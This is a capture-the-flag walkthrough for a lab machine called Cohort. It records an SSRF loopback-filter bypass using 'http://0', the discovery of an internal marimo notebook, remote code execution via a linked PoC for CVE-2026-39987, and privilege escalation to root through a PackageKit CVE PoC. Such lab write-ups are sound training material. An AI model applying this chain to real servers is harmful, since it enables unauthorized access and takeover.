# Cohort - Easy - Linux
## Initial scan

### Nmap scan

22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp  open  http     nginx 1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)

### Host assignment
echo "<ip> cohort.htb" | sudo tee -a /etc/hosts

### Webapp

Resume: Analytics site that validates sources found through given urls(GET request)

Possible vulns:
- Host malicious shell, but will they be blocked by expected formats
- Webhook
- Validating tool CVE

## Vulnerability Assessment

When reuesting to webhook: 


```
Validation service unavailable

We could not reach the validation service. Please try again shortly.
```

The allowed files are:
- CSV 
- JSON
- NDJSON
- Parquet Java

### Possible Parquet Java Exploit

Perhaps this CVE could be interesting: CVE-2025-30065
Schema parsing allows for URL calling.

No can't be the application keeps rejecting.

## Return back to Initial scan

Checking requests, we find it posts to endpoint `/api/validate`
A goal could be bypassing this: `For security, internal and loopback addresses are rejected.`

As a wise man once said: "It's time to brute-force!"

So trying around a bit, we find out that `http://0` works. Let's try and find out if any files can be accessed...

We can access files such as these: `http://0/assets/app.js`


## Getting user flag 

Requesting with status gives us this:

```
{"service":"cohort-edge","status":"ok","generated_by":"nginx","upstreams":[{"name":"marketing","host":"cohort.htb","root":"/var/www/cohort"},{"name":"insights-api","host":"cohort.htb","path":"/api/","target":"127.0.0.1:5000"},{"name":"notebooks","host":"nb-1be3782a8afd3ad5.cohort.htb","target":"127.0.0.1:8888","note":"internal analyst workspace, not for external use"}]}

```
-> virtual host: nb-1be3782a8afd3ad5.cohort.htb
-> Notebook service running on 8888

After a request to `http://0:8888`, we discover its marimo and it is behind an auth wall.

Calling `.../api/version`, we find the used marimo version: `0.20.4`
Which allows us to exploit CVE-2026-39987 using [this POC](https://github.com/alreadyClosed/CVE-2026-39987/blob/2e911450e51b79a41cc92ed06971f5ecbdef982b/CVE-2026-39987.py)

Running our command `python attack.py -i nb-1be3782a8afd3ad5.cohort.htb --any-ssl`, we get access:

```
marimo@cohort:~$ ls
ls
notebooks  user.txt
```

## Getting root flag

Tried stuff:
- enum
- python shell:
```
$ cd root
cd root
sh: 8: cd: can't cd to root
```

Checking packagekit, we find that it is of an older version.
```
marimo@cohort:~$ ^[[200~pkcon --version^[[201~
pkcon --version
1.2.8
```
Allowing for this CVE-2026-41651.
Running [this POC](https://github.com/achrafzaryouh/CVE-2026-41651/blob/main/CVE-2026-41651.py), we achieve root access.
```
.suid_bash-5.2# ls
ls
root.txt
```
